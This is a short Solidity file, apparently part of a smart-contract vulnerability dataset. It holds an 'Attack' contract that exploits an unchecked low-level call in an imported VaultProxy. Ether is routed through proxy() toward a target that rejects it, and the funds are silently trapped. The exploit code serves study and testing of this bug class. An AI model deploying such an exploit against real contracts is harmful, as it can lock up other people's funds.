pragma solidity ^0.4.24;

import "../dataset/unchecked_low_level_calls/0xbaa3de6504690efb064420d89e871c27065cdd52.sol";

// Attacker: routes ether into the Vault via its unchecked proxy() call,
// pointing the inner low-level call at a target that always rejects the
// transfer. Because proxy() never checks the return value, the funds get
// silently trapped in the Vault and the transaction still "succeeds".
contract Attack {
    VaultProxy public victim;

    constructor(address _victim) public {
        victim = VaultProxy(_victim);
    }

    // NOTE: intentionally no payable fallback. When proxy() forwards ether
    // back to this contract with arbitrary calldata, the inner call reverts.
    function attack() public payable {
        // target = this contract (which cannot accept the value) -> inner call fails,
        // but unchecked proxy() swallows the failure and returns success.
        victim.proxy.value(msg.value)(address(this), hex"deadbeef");
    }
}
